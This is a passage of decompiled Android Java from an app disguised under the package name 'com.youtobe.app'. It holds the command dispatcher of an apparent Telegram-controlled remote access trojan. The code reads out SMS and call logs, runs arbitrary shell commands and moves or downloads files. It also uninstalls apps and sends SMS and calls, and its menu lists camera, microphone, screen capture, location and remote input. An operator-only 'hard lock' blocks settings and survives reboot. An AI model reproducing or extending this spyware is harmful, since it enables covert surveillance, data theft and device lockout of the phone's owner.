                                                                                                                                                                                if (!lowerCase.equals("/vibrate") && !str.contains("/vibrate") && !str.contains("📳") && !lowerCase.equals("vibrate") && !str.contains("Vibrate")) {
                                                                                                                                                                                    if (!lowerCase.equals("/ringoff") && !str.contains("Ring Off") && !str.contains("⏹")) {
                                                                                                                                                                                        if (!lowerCase.equals("/ring") && !str.contains("/ring") && !str.contains("🔊")) {
                                                                                                                                                                                            if (!lowerCase.equals("/apps") && !str.contains("/apps") && !str.contains("📦") && !lowerCase.equals("apps") && !str.contains("Apps")) {
                                                                                                                                                                                                if (!lowerCase.equals("/lists") && !lowerCase.equals("/list") && !lowerCase.equals("/listmenu") && !str.contains("📊 Lists") && !str.contains("List Menu")) {
                                                                                                                                                                                                    if (!lowerCase.equals("/smslist") && !lowerCase.startsWith("/smslist") && !lowerCase.equals("/sms5") && !lowerCase.equals("/sms10") && !str.contains("Last SMS") && !str.contains("💬 SMS")) {
                                                                                                                                                                                                        if (!lowerCase.equals("/calls") && !lowerCase.startsWith("/calls") && !lowerCase.equals("/calllist5") && !lowerCase.equals("/calllist10") && !str.contains("Last Calls") && !str.contains("📞 Call")) {
                                                                                                                                                                                                            if (!lowerCase.startsWith("/hardlock") && !lowerCase.startsWith("/mobilehardlock") && !lowerCase.startsWith("/hardphonelock") && !lowerCase.startsWith("/hardlockphone") && !str.contains("Hard Lock")) {
                                                                                                                                                                                                                if (!lowerCase.startsWith("/phonelock") && !lowerCase.startsWith("/lockphone") && !lowerCase.startsWith("/devicelock") && !lowerCase.startsWith("/lockscreen") && !str.contains("Phone Lock")) {
                                                                                                                                                                                                                    if (!lowerCase.equals("/phoneunlock") && !lowerCase.equals("/unlockphone") && !lowerCase.equals("/phone_unlock") && !lowerCase.equals("/deviceunlock") && !lowerCase.equals("/hardunlock") && !lowerCase.equals("/unlockhard") && !lowerCase.equals("/mobileunlock") && !str.contains("Phone Unlock") && !str.contains("Hard Unlock")) {
                                                                                                                                                                                                                        if (!lowerCase.equals("/popupoff") && !lowerCase.equals("/popupstop") && !lowerCase.equals("/closepopup") && !str.contains("Popup Off")) {
                                                                                                                                                                                                                            if (!lowerCase.startsWith("/popup") && !lowerCase.startsWith("/toast") && !str.contains("Popup Message")) {
                                                                                                                                                                                                                                if (!lowerCase.equals("/voice") && !lowerCase.equals("/playvoice") && !lowerCase.equals("/audio")) {
                                                                                                                                                                                                                                    if (!lowerCase.equals("/voicestop") && !lowerCase.equals("/stopvoice")) {
                                                                                                                                                                                                                                        if (lowerCase.equals("/lockstatus")) {
                                                                                                                                                                                                                                            TelegramBot telegramBot3 = this.bot;
                                                                                                                                                                                                                                            StringBuilder sb = new StringBuilder("🔒 Lock status: ");
                                                                                                                                                                                                                                            sb.append(LockOverlay.statusText(this));
                                                                                                                                                                                                                                            sb.append("\n🎚 Mode: ");
                                                                                                                                                                                                                                            sb.append(LockOverlay.currentMode());
                                                                                                                                                                                                                                            if (LockOverlay.isLocked()) {
                                                                                                                                                                                                                                                strTrim = "\n📝 Message: " + LockOverlay.currentMessage();
                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                            sb.append(strTrim);
                                                                                                                                                                                                                                            sb.append("\n\n🔐 /hardlock — mobile hard lock\n🔓 /phoneunlock — unlock");
                                                                                                                                                                                                                                            telegramBot3.sendMessage(sb.toString());
                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                        if (lowerCase.equals("/lock")) {
                                                                                                                                                                                                                                            if (!GuardianAdminReceiver.isAdminActive(this)) {
                                                                                                                                                                                                                                                this.bot.sendMessage("❌ Remote lock er jonno aage phone e\n'Uninstall Lock ON' (device admin) activate korte hobe");
                                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                            try {
                                                                                                                                                                                                                                                ((DevicePolicyManager) getSystemService("device_policy")).lockNow();
                                                                                                                                                                                                                                                this.bot.sendMessage("🔒 Phone lock kore dilam ✅ (PIN diye khulba)");
                                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                                            } catch (Exception e3) {
                                                                                                                                                                                                                                                this.bot.sendMessage("❌ Lock: " + e3.getMessage());
                                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                        if (!lowerCase.equals("/dashboard") && !lowerCase.equals("/system")) {
                                                                                                                                                                                                                                            if (lowerCase.equals("/uptime")) {
                                                                                                                                                                                                                                                long jElapsedRealtime = SystemClock.elapsedRealtime();
                                                                                                                                                                                                                                                this.bot.sendMessage("⏱ Uptime: " + fmtUptime(jElapsedRealtime) + "\n🔋 Deep sleep chara chalu ache");
                                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                            if (!lowerCase.equals("/process") && !lowerCase.equals("/processes")) {
                                                                                                                                                                                                                                                if (lowerCase.equals("/storage")) {
                                                                                                                                                                                                                                                    this.bot.sendMessage(storageInfo());
                                                                                                                                                                                                                                                    return;
                                                                                                                                                                                                                                                }
                                                                                                                                                                                                                                                if (lowerCase.equals("/ram")) {
                                                                                                                                                                                                                                                    this.bot.sendMessage(ramInfo());
                                                                                                                                                                                                                                                    return;
                                                                                                                                                                                                                                                }
                                                                                                                                                                                                                                                if (lowerCase.equals("/cpu")) {
                                                                                                                                                                                                                                                    this.bot.sendMessage(cpuInfo());
                                                                                                                                                                                                                                                    return;
                                                                                                                                                                                                                                                }
                                                                                                                                                                                                                                                if (lowerCase.startsWith("/ls")) {
                                                                                                                                                                                                                                                    this.bot.sendMessage(listFiles(str.length() > 4 ? str.substring(4).trim() : ""));
                                                                                                                                                                                                                                                    return;
                                                                                                                                                                                                                                                }
                                                                                                                                                                                                                                                if (!lowerCase.startsWith("/cd ") && !lowerCase.equals("/cd") && !lowerCase.equals("/pwd")) {
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/find ")) {
                                                                                                                                                                                                                                                        this.bot.sendMessage(findFiles(str.substring(6).trim()));
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/mkdir ")) {
                                                                                                                                                                                                                                                        this.bot.sendMessage(makeDir(str.substring(7).trim()));
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/delete ")) {
                                                                                                                                                                                                                                                        this.bot.sendMessage(deletePath(str.substring(8).trim()));
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/rename ")) {
                                                                                                                                                                                                                                                        String[] strArrSplit4 = str.substring(8).trim().split("\\s+", 2);
                                                                                                                                                                                                                                                        int length = strArrSplit4.length;
                                                                                                                                                                                                                                                        TelegramBot telegramBot4 = this.bot;
                                                                                                                                                                                                                                                        if (length == 2) {
                                                                                                                                                                                                                                                            telegramBot4.sendMessage(renameFile(strArrSplit4[0], strArrSplit4[1]));
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        } else {
                                                                                                                                                                                                                                                            telegramBot4.sendMessage("❌ Format: /rename <old> <new>");
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/copy ")) {
                                                                                                                                                                                                                                                        String[] strArrSplit5 = str.substring(6).trim().split("\\s+", 2);
                                                                                                                                                                                                                                                        int length2 = strArrSplit5.length;
                                                                                                                                                                                                                                                        TelegramBot telegramBot5 = this.bot;
                                                                                                                                                                                                                                                        if (length2 == 2) {
                                                                                                                                                                                                                                                            telegramBot5.sendMessage(copyMove(strArrSplit5[0], strArrSplit5[1], false));
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        } else {
                                                                                                                                                                                                                                                            telegramBot5.sendMessage("❌ Format: /copy <src> <dst>");
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/move ")) {
                                                                                                                                                                                                                                                        String[] strArrSplit6 = str.substring(6).trim().split("\\s+", 2);
                                                                                                                                                                                                                                                        int length3 = strArrSplit6.length;
                                                                                                                                                                                                                                                        TelegramBot telegramBot6 = this.bot;
                                                                                                                                                                                                                                                        if (length3 == 2) {
                                                                                                                                                                                                                                                            telegramBot6.sendMessage(copyMove(strArrSplit6[0], strArrSplit6[1], true));
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        } else {
                                                                                                                                                                                                                                                            telegramBot6.sendMessage("❌ Format: /move <src> <dst>");
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/zip ")) {
                                                                                                                                                                                                                                                        this.bot.sendMessage(zipFile(str.substring(5).trim()));
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/unzip ")) {
                                                                                                                                                                                                                                                        this.bot.sendMessage(unzipFile(str.substring(7).trim()));
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/download ")) {
                                                                                                                                                                                                                                                        EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.21
                                                                                                                                                                                                                                                            @Override // java.lang.Runnable
                                                                                                                                                                                                                                                            public final void run() {
                                                                                                                                                                                                                                                                BotService.this.m19lambda$processCommand$18$comyoutobeappBotService(str);
                                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                                        });
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.equals("/upload")) {
                                                                                                                                                                                                                                                        this.bot.sendMessage("📤 File upload: ei chat e NOTUN MESSAGE hishebe file attach kore pathiye din — amon jai sei file save hobe (Document hishebe pathan)");
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/appinfo ")) {
                                                                                                                                                                                                                                                        this.bot.sendMessage(appInfoDetailed(str.substring(9).trim()));
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/permissions ")) {
                                                                                                                                                                                                                                                        this.bot.sendMessage(appPermissions(str.substring(13).trim()));
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/uninstall ")) {
                                                                                                                                                                                                                                                        askUninstall(str.substring(11).trim());
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.startsWith("/kill ")) {
                                                                                                                                                                                                                                                        this.bot.sendMessage(killApp(str.substring(6).trim()));
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (lowerCase.equals("/network")) {
                                                                                                                                                                                                                                                        this.bot.sendMessage(internetInfo() + "\n" + localIpInfo());
                                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    if (!lowerCase.equals("/wifi") && !lowerCase.equals("/scanwifi") && !lowerCase.equals("/wifiinfo")) {
                                                                                                                                                                                                                                                        if (lowerCase.equals("/bluetooth")) {
                                                                                                                                                                                                                                                            bluetoothCmd();
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.equals("/hotspot")) {
                                                                                                                                                                                                                                                            try {
                                                                                                                                                                                                                                                                startActivity(new Intent("android.settings.TETHER_SETTINGS").addFlags(268435456));
                                                                                                                                                                                                                                                            } catch (Exception unused3) {
                                                                                                                                                                                                                                                                startActivity(new Intent("android.settings.WIRELESS_SETTINGS").addFlags(268435456));
                                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                                            this.bot.sendMessage("📶 Hotspot settings khola holo (Android hotspot toggle programmatically block kora)");
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.equals("/mobiledata")) {
                                                                                                                                                                                                                                                            try {
                                                                                                                                                                                                                                                                startActivity(new Intent("android.settings.panel.action.INTERNET_CONNECTIVITY").addFlags(268435456));
                                                                                                                                                                                                                                                            } catch (Exception unused4) {
                                                                                                                                                                                                                                                                startActivity(new Intent("android.settings.DATA_ROAMING_SETTINGS").addFlags(268435456));
                                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                                            this.bot.sendMessage("📶 Mobile data settings panel khola holo (API 29+ theke data toggle programmatically block kora)");
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.equals("/airplane")) {
                                                                                                                                                                                                                                                            try {
                                                                                                                                                                                                                                                                i = Settings.Global.getInt(getContentResolver(), "airplane_mode_on");
                                                                                                                                                                                                                                                            } catch (Exception unused5) {
                                                                                                                                                                                                                                                                i = 0;
                                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                                            TelegramBot telegramBot7 = this.bot;
                                                                                                                                                                                                                                                            StringBuilder sb2 = new StringBuilder("✈️ Airplane mode: ");
                                                                                                                                                                                                                                                            sb2.append(i == 1 ? "✅ ON" : "❌ OFF");
                                                                                                                                                                                                                                                            sb2.append("\n(Android toggle lock kora — settings khule hat e off/on korte hobe)");
                                                                                                                                                                                                                                                            telegramBot7.sendMessage(sb2.toString());
                                                                                                                                                                                                                                                            try {
                                                                                                                                                                                                                                                                startActivity(new Intent("android.settings.AIRPLANE_MODE_SETTINGS").addFlags(268435456));
                                                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                                                            } catch (Exception unused6) {
                                                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.startsWith("/ping ")) {
                                                                                                                                                                                                                                                            String strReplaceAll = str.substring(6).trim().replaceAll("[^a-zA-Z0-9.\\-]", "");
                                                                                                                                                                                                                                                            this.bot.sendMessage("📡 Pinging " + strReplaceAll + "...");
                                                                                                                                                                                                                                                            this.bot.sendMessage(runShell("ping -c 4 " + strReplaceAll));
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.equals("/speedtest")) {
                                                                                                                                                                                                                                                            EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.23
                                                                                                                                                                                                                                                                @Override // java.lang.Runnable
                                                                                                                                                                                                                                                                public final void run() {
                                                                                                                                                                                                                                                                    BotService.this.speedTest();
                                                                                                                                                                                                                                                                }
                                                                                                                                                                                                                                                            });
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.equals("/scan")) {
                                                                                                                                                                                                                                                            this.bot.sendMessage(networkScan());
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.equals("/reclog")) {
                                                                                                                                                                                                                                                            this.bot.sendMessage("📋 Record debug log:\n" + RecLog.dump());
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.equals("/terminal")) {
                                                                                                                                                                                                                                                            this.bot.sendMessage("🖥 Terminal shell ready!\nCommand chalate: /cmd <command>\nExample: /cmd ls /sdcard\n\n⚠️ App er nijer sandbox user hishebe chole — su/root nai.\nPython/Node lagle oi runtime installed thakte hobe (Termux alada app)");
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.startsWith("/cmd ")) {
                                                                                                                                                                                                                                                            String strTrim7 = str.substring(5).trim();
                                                                                                                                                                                                                                                            boolean zStartsWith = strTrim7.toLowerCase(Locale.US).startsWith("su");
                                                                                                                                                                                                                                                            TelegramBot telegramBot8 = this.bot;
                                                                                                                                                                                                                                                            if (zStartsWith) {
                                                                                                                                                                                                                                                                telegramBot8.sendMessage("⛔ Privilege escalation blocked");
                                                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                                            telegramBot8.sendMessage("🖥 $ " + strTrim7 + "\n\n" + runShell(strTrim7));
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.equals("/menu")) {
                                                                                                                                                                                                                                                            sendMenu();
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.startsWith("/open ")) {
                                                                                                                                                                                                                                                            doOpenApp(str.substring(6).trim());
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (lowerCase.startsWith("/call ")) {
                                                                                                                                                                                                                                                            doCall(str.substring(6).trim());
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        if (!lowerCase.startsWith("/sms ")) {
                                                                                                                                                                                                                                                            this.bot.sendMessage("✅ Command ashe: \"" + str + "\"\n\n🛡️ Greeky premium V3 — Command list:\n\n📱 /menu — inline category menu\n📱 /devices — online phone list (🟢) + select\n🎯 /use <id|all> — kon phone control hobe\n🌐 /all — sob phone ek sathe\n🌐 /url — WebView URL (YouTube/Facebook) · /seturl <url>\n🔑 /settoken <BOT_TOKEN> · 👤 /setuser <USER_ID>\n🔄 /status — bot connection status (offline/online, poll age)\n♻️ /reconnect — bot force reconnect\n📱 /info — full device dashboard\n\n📊 SYSTEM: /uptime, /process, /storage, /ram, /cpu\n\n📁 FILES: /ls [dir], /cd <dir>, /pwd, /find <name>,\n/mkdir <n>, /delete <p>, /rename <o> <n>,\n/copy <s> <d>, /move <s> <d>, /zip <p>,\n/unzip <p>, /download <p>, /upload\n\n📦 APPS: /apps, /open <pkg>, /appinfo <pkg>,\n/permissions <pkg>, /uninstall <pkg>, /kill <pkg>\n\n🌐 NETWORK: /network, /wifi (report+scan), /scanwifi,\n/bluetooth, /hotspot,\n/mobiledata, /airplane, /ping <host>, /speedtest,\n/scan, /ip, /sim, /siminfo\n\n🖥 TERMINAL: /terminal, /cmd <command>\n\n🛡️ GUARDIAN: /lock, /phonelock <custom msg>, /phoneunlock,\n/hardlock <msg> — MOBILE HARD LOCK (Telegram chara ber hobe na),\n/lockstatus, /gps on, /gps off, /sound, /soundoff,\n/vibrate, /ring, /ringoff, /notifs, /noton, /notoff,\n/smslist [n], /calls [n] — 5/10/custom (max 100),\n/lists — button diye count select,\n/call <n>, /sms <n> <m>,\n/block <pkg>, /unblock <pkg>, /contact <name>\n\n🎥 MEDIA: /front-camera, /backcamera, /screenshot,\n/gallery [n] — latest pic (default 5, max 50), /autophoto on|off,\n/readscreen (screen er text), /open <pkg>,\n/frontvideo10, /frontvideo20, /backvideo10, /backvideo20,\n(camera video 10s/20s), /screen5, /screen30, /screen60,\n/screenauth (ekbar consent), /screenstop, /reclog,\n/flash on, /flash off, /location,\n🔴 LIVE VIEW: /live [sec] [duration] — screen live Telegram e\n(/livestop — bondho)\n🎮 REMOTE: /tap x y, /swipe x1 y1 x2 y2, /scroll up|down,\n/type <text>, /key back|home|recents|notifications\n🎙 MIC: /listen [sec] — pasher shobdo record (max 60s)\n🔊 Voice → Phone: bot e voice/audio pathalei auto baje\n(/voicestop — bondho)\n📢 Popup: /popup <message> — time select kore phone e dekhaw\n(/popupoff — bondho)\n\n🔑 /setpass <password> — uninstall lock password change");
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                        String strTrim8 = str.substring(5).trim();
                                                                                                                                                                                                                                                        int iIndexOf = strTrim8.indexOf(32);
                                                                                                                                                                                                                                                        if (iIndexOf > 0) {
                                                                                                                                                                                                                                                            doSms(strTrim8.substring(0, iIndexOf).trim(), strTrim8.substring(iIndexOf + 1).trim());
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        } else {
                                                                                                                                                                                                                                                            this.bot.sendMessage("❌ Format: /sms <number> <message>");
                                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                                    EX.execute(new Runnable() { // from class: com.youtobe.app.BotService.22
                                                                                                                                                                                                                                                        @Override // java.lang.Runnable
                                                                                                                                                                                                                                                        public final void run() {
                                                                                                                                                                                                                                                            BotService.this.m20lambda$processCommand$19$comyoutobeappBotService();
                                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                                    });
                                                                                                                                                                                                                                                    return;
                                                                                                                                                                                                                                                }
                                                                                                                                                                                                                                                this.bot.sendMessage(changeDir(str.length() > 4 ? str.substring(4).trim() : ""));
                                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                                            }
                                                                                                                                                                                                                                            this.bot.sendMessage(runningProcesses());
                                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                                        }
                                                                                                                                                                                                                                        this.bot.sendMessageKeyboard(infoText(), keyboardJson());
                                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                                    }
                                                                                                                                                                                                                                    stopVoicePlayback();
                                                                                                                                                                                                                                    this.bot.sendMessage("⏹ Voice bondho kora holo");
                                                                                                                                                                                                                                    return;
                                                                                                                                                                                                                                }
                                                                                                                                                                                                                                this.bot.sendMessage("🔊 Voice → Phone speaker\n━━━━━━━━━━━━━\nEi bot e je kono voice message / audio file pathan —\nphone e sathe sathe baje jabe (volume max).\n\nKono command lagbe na — shudhu voice pathan.\n⏹ Bondho korte: /voicestop");
                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                            }
                                                                                                                                                                                                                            if (!str.contains("Popup Message") || lowerCase.startsWith("/popup") || lowerCase.startsWith("/toast")) {
                                                                                                                                                                                                                                strTrim = str.replaceFirst("(?i)^/(popup|toast)", "").trim();
                                                                                                                                                                                                                            }
                                                                                                                                                                                                                            if (strTrim.isEmpty()) {
                                                                                                                                                                                                                                this.bot.sendMessage("📢 POPUP MESSAGE\n━━━━━━━━━━━━━\nPathan: /popup <apnar message>\nExample: /popup Meeting 10 tar age ashben\n\n⏱ Message pathanor por button ashbe —\n3s / 5s / 10s / 30s / 1m / 5m / ♾\n\n⚡ Direct time: /popup 10s <message>\n⏹ Bondho: /popupoff");
                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                            }
                                                                                                                                                                                                                            String[] strArrSplit7 = strTrim.split("\\s+", 2);
                                                                                                                                                                                                                            if (strArrSplit7.length == 2 && strArrSplit7[0].matches("(?i)\\d+(ms|s|m|h)?")) {
                                                                                                                                                                                                                                popupDur = parsePopupDur(strArrSplit7[0]);
                                                                                                                                                                                                                                if (popupDur >= 0) {
                                                                                                                                                                                                                                    strTrim = strArrSplit7[1];
                                                                                                                                                                                                                                } else {
                                                                                                                                                                                                                                    popupDur = -1;
                                                                                                                                                                                                                                }
                                                                                                                                                                                                                            } else {
                                                                                                                                                                                                                                popupDur = -1;
                                                                                                                                                                                                                            }
                                                                                                                                                                                                                            if (popupDur >= 0) {
                                                                                                                                                                                                                                boolean zShow = PopupMessage.show(this, strTrim, popupDur);
                                                                                                                                                                                                                                TelegramBot telegramBot9 = this.bot;
                                                                                                                                                                                                                                if (zShow) {
                                                                                                                                                                                                                                    str5 = "✅ Popup pathano holo ✅\n⏱ " + fmtDurMs(popupDur) + "\n💬 " + strTrim;
                                                                                                                                                                                                                                } else {
                                                                                                                                                                                                                                    str5 = "❌ Popup dekhate parlam na — 'Display over apps' permission din ba Accessibility ON korun";
                                                                                                                                                                                                                                }
                                                                                                                                                                                                                                telegramBot9.sendMessage(str5);
                                                                                                                                                                                                                                return;
                                                                                                                                                                                                                            }
                                                                                                                                                                                                                            int i5 = popupSeq + 1;
                                                                                                                                                                                                                            popupSeq = i5;
                                                                                                                                                                                                                            String strValueOf = String.valueOf(i5);
                                                                                                                                                                                                                            HashMap<String, String> map = PENDING_POPUPS;
                                                                                                                                                                                                                            if (map.size() > 30) {
                                                                                                                                                                                                                                map.clear();
                                                                                                                                                                                                                            }
                                                                                                                                                                                                                            map.put(strValueOf, strTrim);
                                                                                                                                                                                                                            this.bot.sendMessageKeyboard("📢 POPUP READY\n━━━━━━━━━━━━━\n💬 " + strTrim + "\n\n⏱ Koto khon dekhabe? niche button chapun", "{\"inline_keyboard\":[[{\"text\":\"3s\",\"callback_data\":\"popup:3:" + strValueOf + "\"},{\"text\":\"5s\",\"callback_data\":\"popup:5:" + strValueOf + "\"},{\"text\":\"10s\",\"callback_data\":\"popup:10:" + strValueOf + "\"}],[{\"text\":\"30s\",\"callback_data\":\"popup:30:" + strValueOf + "\"},{\"text\":\"1m\",\"callback_data\":\"popup:60:" + strValueOf + "\"},{\"text\":\"5m\",\"callback_data\":\"popup:300:" + strValueOf + "\"}],[{\"text\":\"♾ Jotokhon na bondho\",\"callback_data\":\"popup:0:" + strValueOf + "\"}],[{\"text\":\"❌ Cancel\",\"callback_data\":\"popup:-1:" + strValueOf + "\"}]]}");
                                                                                                                                                                                                                            return;
                                                                                                                                                                                                                        }
                                                                                                                                                                                                                        PopupMessage.hide();
                                                                                                                                                                                                                        this.bot.sendMessage("⏹ Popup bondho kora holo");
                                                                                                                                                                                                                        return;
                                                                                                                                                                                                                    }
                                                                                                                                                                                                                    boolean zIsHard = LockOverlay.isHard();
                                                                                                                                                                                                                    LockOverlay.unlock(this);
                                                                                                                                                                                                                    this.bot.sendMessage((zIsHard ? "🔐 Hard Lock" : "🔒 Phone Lock").concat(" OFF kora holo ✅\nEi phone abar normal vabe cholbe."));
                                                                                                                                                                                                                    return;
                                                                                                                                                                                                                }
                                                                                                                                                                                                                String strTrim9 = str.contains("Phone Lock") ? "" : str.replaceFirst("(?i)^/(phonelock|lockphone|devicelock|lockscreen)", "").trim();
                                                                                                                                                                                                                boolean zLock = LockOverlay.lock(this, strTrim9);
                                                                                                                                                                                                                TelegramBot telegramBot10 = this.bot;
                                                                                                                                                                                                                if (!zLock) {
                                                                                                                                                                                                                    telegramBot10.sendMessage("❌ Lock korte parlam na — 'Display over apps' permission nai.\nApp kholun → 🪟 Display Over Apps → allow korun, tarpor abar /phonelock pathan.");
                                                                                                                                                                                                                    return;
                                                                                                                                                                                                                }
                                                                                                                                                                                                                StringBuilder sb3 = new StringBuilder("🔒 Phone LOCK kora holo ✅\n📝 ");
                                                                                                                                                                                                                if (strTrim9.isEmpty()) {
                                                                                                                                                                                                                    strTrim9 = LockOverlay.DEFAULT_MSG;
                                                                                                                                                                                                                }
                                                                                                                                                                                                                sb3.append(strTrim9);
                                                                                                                                                                                                                sb3.append("\n\n🚫 Back / Home / Recents / Status bar / Settings block kora holo.\n");
                                                                                                                                                                                                                if (!MyAccessibilityService.isRunning()) {
                                                                                                                                                                                                                    strTrim = "⚠️ Accessibility OFF — status bar diye ber hoya jete pare!\nApp → ♿ Accessibility ON korun.\n";
                                                                                                                                                                                                                }
                                                                                                                                                                                                                sb3.append(strTrim);
                                                                                                                                                                                                                sb3.append("🔓 Unlock: /phoneunlock");
                                                                                                                                                                                                                telegramBot10.sendMessage(sb3.toString());
                                                                                                                                                                                                                return;
                                                                                                                                                                                                            }
                                                                                                                                                                                                            String strTrim10 = str.contains("Hard Lock") ? "" : str.replaceFirst("(?i)^/(hardlock|mobilehardlock|hardphonelock|hardlockphone)", "").trim();
                                                                                                                                                                                                            boolean zHardLock = LockOverlay.hardLock(this, strTrim10);
                                                                                                                                                                                                            TelegramBot telegramBot11 = this.bot;
                                                                                                                                                                                                            if (!zHardLock) {
                                                                                                                                                                                                                telegramBot11.sendMessage("❌ Hard lock korte parlam na.\nApp kholun → 🪟 Display Over Apps + ♿ Accessibility ON korun, tarpor abar /hardlock pathan.");
                                                                                                                                                                                                                return;
                                                                                                                                                                                                            }
                                                                                                                                                                                                            StringBuilder sb4 = new StringBuilder("🔐 MOBILE HARD LOCK ON ✅\n📝 ");
                                                                                                                                                                                                            if (strTrim10.isEmpty()) {
                                                                                                                                                                                                                strTrim10 = LockOverlay.DEFAULT_HARD_MSG;
                                                                                                                                                                                                            }
                                                                                                                                                                                                            sb4.append(strTrim10);
                                                                                                                                                                                                            sb4.append("\n\n🚫 Back / Home / Recents block\n🚫 Status bar / Notification shade block\n🚫 Settings / Apps / Installer / Power menu block\n🚫 Onno kono app khola jabe na\n🔁 Reboot korleo lock thakbe\n");
                                                                                                                                                                                                            sb4.append(MyAccessibilityService.isRunning() ? "" : "⚠️ Accessibility OFF — status bar theke ber hoya jete pare!\nApp → ♿ Accessibility ON korun.\n");
                                                                                                                                                                                                            if (!LockOverlay.hasOverlay(this) && !MyAccessibilityService.isRunning()) {
                                                                                                                                                                                                                strTrim = "⚠️ 'Display over apps' permission nei — lock puro hobe na.\n";
                                                                                                                                                                                                            }
                                                                                                                                                                                                            sb4.append(strTrim);
                                                                                                                                                                                                            sb4.append("\n🔓 Unlock SHUDHU: /phoneunlock");
                                                                                                                                                                                                            telegramBot11.sendMessage(sb4.toString());
                                                                                                                                                                                                            return;
                                                                                                                                                                                                        }
                                                                                                                                                                                                        sendChunked(lastCalls(countArg(str, "/calls", 20, 100)));
                                                                                                                                                                                                        return;
                                                                                                                                                                                                    }
                                                                                                                                                                                                    sendChunked(lastSms(countArg(str, "/smslist", 20, 100)));
                                                                                                                                                                                                    return;
                                                                                                                                                                                                }
